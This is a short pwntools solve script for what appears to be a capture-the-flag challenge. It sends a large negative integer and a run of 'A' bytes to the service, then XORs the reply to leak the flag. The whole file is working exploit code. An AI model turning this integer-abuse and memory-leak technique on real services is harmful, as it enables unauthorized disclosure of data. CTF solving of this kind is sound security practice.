from pwn import *

context.terminal = ['tmux', 'splitw', '-h']

#r = process('./container/chall')
r = remote(sys.argv[1] if len(sys.argv) > 1 else 'localhost', int(sys.argv[2]) if len(sys.argv) > 2 else 50000)
#gdb.attach(r, """c""")

r.sendline(str((-1<<31)+1).encode())
r.sendline(b"A"*0xff)
r.recvuntil(b"Result: ")
res = r.recvline().strip()
flag = xor(b"A"*0xff, res)
print(flag)
#r.interactive()